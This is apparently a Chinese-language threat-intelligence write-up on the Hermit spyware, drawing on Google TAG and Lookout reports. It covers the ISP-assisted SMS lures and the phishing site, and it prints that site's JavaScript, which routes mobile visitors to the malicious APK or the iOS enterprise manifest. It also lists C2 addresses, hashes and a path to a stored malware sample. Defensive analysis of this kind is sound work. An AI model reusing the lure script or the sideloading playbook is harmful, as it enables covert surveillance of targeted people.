# [APT] Hermit RCS Lab 运营商断网短信诱装高危权限监控应用

* **攻击类型**：商业间谍软件（Commercial Surveillanceware） / 运营商协同断网短信诱骗与 Drive-by 侧载（Android 未知来源侧载 & iOS 企业签名分发）× 模块化高危权限窃密
* **活跃时间与地区**：最早至少 2019 年在意大利反腐行动中被当地执法机构部署（2021 年意大利众议院公开文件提及 iOS 版本）；被动 DNS 记录另指向叙利亚东北部库尔德语区（Rojava）；2022 年 4 月在哈萨克斯坦全国性抗议发生四个月后被捕获用于当地定向监控（核心分析样本于 2022 年 5 月 27 日上传 VirusTotal）；2022 年 6 月 16 日与 6 月 23 日先后由 Lookout 与 Google TAG（联合 Project Zero）披露，已确认受害者位于**意大利**与**哈萨克斯坦**；已获取 **16 个**功能模块（代码中存在至少 **25 个**模块编号），核心配置支持 **20 余项**定制参数，iOS 载荷内含 **6 个**提权漏洞利用（含 `CVE-2021-30883` 与 `CVE-2021-30983` 两枚当时尚未公开修复的 0-day）。
* **涉事软件与样本**：
  * **涉事厂商与恶意家族**：`Hermit`（以 C2 特定服务器路径命名），由意大利“合法拦截”商业间谍软件厂商 **RCS Lab S.p.A**（总部米兰，自 2012 年起曾代理 HackingTeam / Memento Labs）与疑似空壳公司 **Tykelab Srl**（总部罗马，共用 SSL 证书且同时出现 `RCS` 与 `Tykelab` 字段）开发。
  * **伪装应用与包名/企业证书**：
    * iOS 企业分发载荷：`WhatsApp.ipa`（清单文件 `apn.plist`，`bundle-identifier`：`com.ios.Carrier`，`title`：`WAServices`），由 **3-1 Mobile SRL**（Developer ID：`58UP7GFWAA`）通过 Apple Developer Enterprise Program 签名分发。
    * Android 伪装载体：`WAServices.apk`（WhatsApp 修复应用）、`oppo.service`（仿冒 Oppo 官方客服并打开哈萨克语支持页 `http://oppo-kz.custhelp[.]com`），以及仿冒 Samsung、Vivo 和意大利主流通信运营商的 APK。
  * **Drive-by 诱骗与仿冒域名**：`www.fb-techsupport[.]com`、`119-tim[.]info`、`133-tre[.]info`、`146-fastweb[.]info`、`155-wind[.]info`、`159-windtre[.]info`、`iliad[.]info`、`kena-mobile[.]info`、`mobilepays[.]info`、`my190[.]info`、`poste-it[.]info`、`ho-mobile[.]online`、`wind-h3g[.]info`、`store-apple[.]info`、`cloud-apple[.]info`、`amex-co[.]info`、`rojavanetwork[.]info`（仿冒 Rojava Network）、`milf[.]house`、`mobdemo[.]info`。
  * **C2 基础设施与推送通道**：
    * 推送指令通道：Firebase Cloud Messaging（`project1-c094e[.]appspot[.]com`、`fintur-a111a[.]appspot[.]com`、`safekeyservice-972cd[.]appspot[.]com`、`comxdjajxclient[.]appspot[.]com`、`comtencentmobileqq-6ffb5[.]appspot[.]com`）及华为推送服务（Huawei Messaging Service）。
    * 数据回传与模块下发 C2：`45.148.30[.]122:58442`（代理指向哈萨克斯坦努尔苏丹 ISP `STS Telecom` 托管的真实 C2 `85.159.27[.]61:8442`）、`93.39.197[.]234:8443`、`2.229.68[.]182:8442`、`2.228.150[.]86:8443`、`93.57.84[.]78:8443`（与 Tykelab 共享 SSL 证书的关联 IP `93.51.226[.]53`）。
  * **核心样本哈希**：
    * **SHA-256（Google TAG 披露，9 枚 APK）**：`fe95855691cada4493641bc4f01eb00c670c002166d6591fe38073dd0ea1d001`（重点逆向样本）、`e38d7ba21a48ad32963bfe6cb0203afe0839eca9a73268a67422109da282eae3`、`243ea96b2f8f70abc127c8bc1759929e3ad9efc1dec5b51f5788e9896b6d516e`、`a98a224b644d3d88eed27aa05548a41e0178dba93ed9145250f61912e924b3e9`、`c26220c9177c146d6ce21e2f964de47b3dbbab85824e93908d66fa080e13286f`、`0759a60e09710321dfc42b09518516398785f60e150012d15be88bbb2ea788db`、`8ef40f13c6192bd8defa7ac0b54ce2454e71b55867bdafc51ecb714d02abfd1a`、`9146e0ede1c0e9014341ef0859ca62d230bea5d6535d800591a796e8dfe1dff9`、`6eeb683ee4674fd5553fdc2ca32d77ee733de0e654c6f230f881abf5752696ba`
    * **SHA-1（Lookout 披露核心应用，8 枚）**：`ca101ddfcf6746ffa171dc3a0545ebd017bf689a`、`b1dfb2be760d209846f2147ce32560954d2f71b5`、`cf610aae906ffcfd52c08d6ba03d9ce2c9996ac8`、`22f49fa7fe1506d2639f08e9ae198e262396c052`、`97ead8dec0bf601ba452b9e45bb33cb4a3bf830f`、`527141e1ee5d76b55b7c7640f7dcf222cb93e010`、`4f8145805eec0c4d8fc32b020744d4f3f1e39ccb`、`9f949b095c2ab4b305b2ea168ae376adbba72ffb`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：协同运营商断网制造焦虑与短信定向投链（接触与引流）

* **行为序列与强迫交互**：
  1. **运营商侧精准切断移动数据**：在部分行动中，Google TAG 研判攻击者与目标所在地的互联网服务提供商（ISP）协同配合，预先人为关闭特定目标手机的移动数据网络（Mobile Data Connectivity），制造“突然断网”的紧迫故障场景。
  2. **发送仿冒运营商或社交客服短信链接**：断网发生后，攻击者随即向受害者手机发送一条包含唯一跟踪链接的诱骗短信，要求受害者点击并安装应用以恢复移动数据连接；正因该场景依赖“修网络”托词，绝大多数载荷都伪装成当地移动运营商客户端（如意大利 TIM、Tre、Fastweb、Wind/WindTre、Iliad、Kena Mobile、Ho. Mobile、PosteMobile 等仿冒域名）。
  3. **无 ISP 配合时的社交通讯恢复替代剧本**：当无法联合 ISP 断网时，攻击者切换为冒充社交/即时通讯技术支持（如 `www.fb-techsupport[.]com`、或面向叙利亚的 `rojavanetwork[.]info`），谎称目标社交账号被暂停，需安装指定“验证修复工具”才可收到解封确认短信。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**（Google TAG 对运营商断网短信场景的披露）
> * 攻击者配合 ISP 切断目标移动数据后，通过短信发送唯一恶意链接，声称目标需点击下载安装指定运营商应用才能恢复移动数据连接。

#### 阶段 2：端侧识别跳转与 Drive-by 侧载 / 企业签名绕过（诱导进入与下载/侧载）

* **行为序列与强迫交互**：
  1. **钓鱼落地页按终端类型动态分流投毒**：以攻击者控制的意大利语站点 `www.fb-techsupport[.]com` 为例，页面以 Facebook 帮助中心样式展示 `Facebook`、`WhatsApp`、`Instagram` 三个带扳手修复角标的图标，引导用户安装对应验证修复软件。页面内嵌 JavaScript 会检测 `navigator.userAgent`：当目标点击 Facebook 或 Instagram 图标时，一律跳转至官方 Google Play 或 Apple App Store 正常页面以迷惑审查；唯有点击 **WhatsApp** 图标时，Android 用户直接触发下载恶意安装包 `WAServices.apk`，iPhone/iPad 用户则触发 `itms-services://?action=download-manifest&url=https://www.fb-techsupport.com/Room/apn.plist` 企业分发协议，桌面端访问者直接跳转至 `http://www.whatsapp.com`。
  2. **绕过官方商店手动开启侧载信任**：Hermit 载荷从未上架 Google Play 或 Apple App Store。
     * **Android 端侧**：系统弹出阻断或安装确认，要求受害者手动开启“允许安装未知来源应用（Unknown Sources）”并完成 APK 安装。
     * **iOS 端侧**：利用 **3-1 Mobile SRL**（`58UP7GFWAA`）的 Apple Developer Enterprise Program 企业证书，经 `itms-services` 直接将 `WhatsApp.ipa`（`com.ios.Carrier` / `WAServices`）侧载至任意未越狱设备，用户需完成企业描述文件/证书信任（仍受 iOS 沙箱约束，但可绕过 App Store 审核）。
* **真实诱骗原话 / 界面文案**：

> **【攻击者网页 `www.fb-techsupport[.]com` 顶部与正文意大利语原话】**
> * `"Centro assistenza"`（“帮助中心”）
> * `"Ripristino Account Sospeso"`（“恢复已暂停账号”）
> * `"Scarica e installa, seguendo le indicazioni sullo schermo, l'applicazione per la verifica e il ripristino del tuo account sospeso. Al termine della procedura riceverai un SMS di conferma sblocco."`（“请按照屏幕提示下载并安装用于验证和恢复您已暂停账号的应用程序。操作完成后，您将收到一条确认解封的短信。”）

![阶段 2 实景（报告原图）：攻击者控制的意大利语钓鱼页面 fb-techsupport[.]com，以「Ripristino Account Sospeso（恢复已暂停账号）」诱导受害者下载安装带扳手修复角标的通信验证应用](../../../../assets/report_screenshots/p1_perm/blog-google-228d6ef1c4_2e0ae701.png)

#### 阶段 3：真网页 WebView 掩护、高危权限索取与本地漏洞/无 Root 强制引导（端内强迫交互与权限授权）

* **行为序列与强迫交互**：
  1. **WebView 加载官方支持页作“白壳”掩护**：Victim 启动恶意应用后，程序先依据参数 `hidden` 决定是否隐藏桌面图标，同时通过内置 `WebView` 加载参数 `redirectUrl` 指向的正版官网页面（例如在哈萨克斯坦行动中，`oppo.service` 直接打开哈萨克语 Oppo 官方客服页面 `http://oppo-kz.custhelp[.]com`，Samsung 仿冒版打开 Samsung 官方页面），令受害者在前台浏览正常网页，丝毫未觉后台监控已启动。
  2. **Android 安装即申领大范围清单权限**：核心 APK 通过 `AndroidManifest.xml` 一次性申请大量敏感权限（含通话、短信、录音、通讯录、定位、相机、存储等）。
  3. **反沙箱/反篡改校验与双重提权路径**：解密内嵌配置后，Hermit 先核查是否运行在模拟器中、应用签名是否与 `certificateSignature` 一致（若失败且 `deleteApk` 为真则清理安装包）。随后 Android 端探测本地是否存在 `127.0.0.1:500` 监听的漏洞利用 Root 服务或 `su` 二进制（会尝试篡改 `SuperSU` 的 `shared_preferences` 以免交互执行 Root 命令），从而静默开启**无障碍服务（Accessibility Services）**、**通知监听（Notification Listener）**、**应用使用状态**及**忽略电池优化**；**若设备未 Root 或利用失败，模块会主动向用户弹出界面提示，引导受害者手动点击授予相同的高危权限**。
  4. **iOS 端内置 6 枚提权漏洞逃逸沙箱**：由于 iOS 企业签名包仍受沙箱限制，攻击者在 `com.ios.Carrier` 内部封装了通用提权利用封装器及 6 个漏洞（`CVE-2018-4344` / LightSpeed、`CVE-2019-8605` / SockPort2、`CVE-2020-3837` / TimeWaste、`CVE-2020-9907` / AveCesare、`CVE-2021-30883` / Clicked2、`CVE-2021-30983` / Clicked3），其中前 4 个源自公开越狱社区，后 2 个被发现时疑似尚未修复的 0-day。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**（依据 Lookout 对无 Root 权限分支及 Telegram/WhatsApp 模块的披露）
> * 当无法自动获取 Root 权限静默开启无障碍或通知监听时，Hermit 模块会向受害者弹出操作提示，诱导其手动授权以达成同等监控目标；另有专属 `Telegram` 与 `WhatsApp` 模块负责弹窗提示受害者重装对应聊天软件（其中 `Telegram` 模块要求安装指定下载 APK，未 Root 时直接弹窗诱骗重装，已 Root 则静默卸载重装并迁移旧聊天数据、修改 SELinux 上下文与文件属主；`WhatsApp` 模块则提示通过 Play Store 重装）。

#### 阶段 4：云端按需下发 25+ 模块、反取证压制告警与全量窃密（窃密、盗刷与收割）

* **行为序列与强迫交互**：
  1. **Firebase / 华为推送唤醒与二阶段模块热加载**：核心本体借助 Firebase Cloud Messaging 或 Huawei Messaging Service 接收指令，通过 `DexClassLoader` API 从二阶段 C2（如 `45.148.30[.]122:58442` 代理至 `85.159.27[.]61:8442`）动态下载并加载至少 25 类远程模块中的所需载荷。
  2. **静默拦截告警通知实现反发现**：`Notification Listener` 模块在后台监听并外传系统全部通知内容，一旦检测到非 Hermit 自身发出但内容提及 Hermit 应用的通知（例如安全软件或系统隐私告警），立即自动将其滑除或延后静音（Dismiss / Snooze）。
  3. **多维度证据级隐私收割与 HMAC 验签回传**：已获取的 16 个模块与核心本体协同采集通话记录、发起及重定向电话、录音（`Audio`）、拍照（`Camera`）、Root `screencap` 截屏（`Screen Capture`）、前台应用轨迹（`Accessibility Event`）、实时与后续剪贴板内容（`Clipboard`）、短信、通讯录、日历与参会人、浏览器书签及搜索词、邮箱账号、设备详情及全盘文件（Root 越权拷贝），iOS 端则直接窃取 WhatsApp 数据库等本地文件；所有回传数据均附带预共享密钥 `psk` 生成的 **HMAC** 校验码以保障执法/情报“证据完整性”。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **钓鱼页终端精准投毒脚本（提取自 `www.fb-techsupport[.]com`）**：仅针对移动端 `WhatsApp` 入口下发恶意包，其余社交图标均导向官方商店以掩人耳目：
  ```javascript
  if(navigator.userAgent.includes("Android")) {
      document.getElementById("linkFacebook").href = "https://play.google.com/store/apps/details?id=com.facebook.katana";
      document.getElementById("linkWhatsApp").href = "WAServices.apk";
      document.getElementById("linkInstagram").href = "https://play.google.com/store/apps/details?id=com.instagram.android";
  } else if(navigator.userAgent.includes("iPhone") || navigator.userAgent.includes("iPad")) {
      document.getElementById("linkFacebook").href = "https://apps.apple.com/it/app/facebook/id284882215";
      document.getElementById("linkWhatsApp").href = "itms-services://?action=download-manifest&url=https://www.fb-techsupport.com/Room/apn.plist";
      document.getElementById("linkInstagram").href = "https://apps.apple.com/it/app/instagram/id389801252";
  } else {
      location.href="http://www.whatsapp.com";
  }
  ```

![静态逆向实证（报告原图）：fb-techsupport[.]com 页面的 JavaScript 分流脚本，仅将移动端 WhatsApp 按钮绑定至恶意 Android APK 与 iOS 企业清单](../../../../assets/report_screenshots/p1_perm/blog-google-228d6ef1c4_03334227.png)

* **iOS 企业分发清单配置（`apn.plist`）**：声明企业应用包名 `com.ios.Carrier` 与展示名 `WAServices`，通过 `itms-services` 协议分发 `WhatsApp.ipa`：
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
  <plist version="1.0">
  <dict>
      <key>items</key>
      <array>
          <dict>
              <key>assets</key>
              <array>
                  <dict>
                      <key>kind</key>
                      <string>software-package</string>
                      <key>url</key>
                      <string>https://[URL]/WhatsApp.ipa</string>
                  </dict>
              </array>
              <key>metadata</key>
              <dict>
                  <key>bundle-identifier</key>
                  <string>com.ios.Carrier</string>
                  <key>bundle-version</key>
                  <string>1.0</string>
                  <key>kind</key>
                  <string>software</string>
                  <key>title</key>
                  <string>WAServices</string>
              </dict>
          </dict>
      </array>
  </plist>
  ```

![静态逆向实证（报告原图）：iOS 企业分发清单文件 apn.plist 原文，声明包名 com.ios.Carrier 与标题 WAServices](../../../../assets/report_screenshots/p1_perm/blog-google-228d6ef1c4_60b8aafe.png)

* **Android 端原生解码与 20+ 定制参数表（样本 `fe958556...`）**：
  * 新版样本将配置加密存放在 `res/raw/out` 资源中，采用 **105 字节 XOR 密钥**加密并由原生库 `libvoida2dfae4581f5.so` 解码（旧版则在 Java 层使用较短 XOR 密钥）；通信载荷采用 Protobuf 加密（`fp`、`pk`）与 `xAuthToken` HTTP 头鉴权。
  * 关键可配置参数包括：`vps`（C2 证书指纹/IP/端口）、`p1,p3,p4,p5,p6`（各 C2 接口路径）、`redirectUrl`（启动时加载的掩护官网）、`hidden`（是否隐藏桌面图标）、`vpsseed`（配合 `android_id` 生成唯一设备标识）、`certificateSignature`（签名自校验防重打包）、`wdpn` / `wdcn`（目标交互应用包名及服务组件名）、`deleteApk`（反模拟器失败后是否删包）、`psk`（HMAC 预共享密钥）以及 `applicationId` / `gcmSenderId` / `projectId` / `storageBucket` / `apiKey`（Firebase 推送配置）。
* **动态模块加载与漏洞 Root 服务探测**：核心抽象类 `Module` 中定义了 `Events` 枚举及漏洞事件常量，通过 `DexClassLoader` 动态加载远程模块；若漏洞提权成功，设备本地 `127.0.0.1:500` 将启动 Root 服务供核心应用 `ping` 调用；同时 `File Download`、`File Upload`、`Screen Capture` 与 `Telegram` 等模块均内置 Root/非 Root 双分支逻辑（含篡改 `SuperSU` 配置实现静默提权及修改 `Telegram` 目录 SELinux 上下文与属主）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Google TAG: Hermit Spyware in Italy and Kazakhstan](https://blog.google/threat-analysis-group/italian-spyware-vendor-targets-users-in-italy-and-kazakhstan)
  * [Lookout: Hermit Spyware Discovery](https://www.lookout.com/threat-intelligence/article/hermit-spyware-discovery)
* 本地真实样本总库归档（SHA-256 `6eeb683ee4674fd5553fdc2ca32d77ee733de0e654c6f230f881abf5752696ba`）：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/Unknown_6eeb683ee4674fd5553fdc2ca32d77ee733de0e654c6f230f881abf5752696ba.zip`；静态特征：BIND_ACCESSIBILITY_SERVICE, SYSTEM_ALERT_WINDOW, REQUEST_INSTALL_PACKAGES, BIND_NOTIFICATION_LISTENER_SERVICE, READ_SMS, RECEIVE_SMS
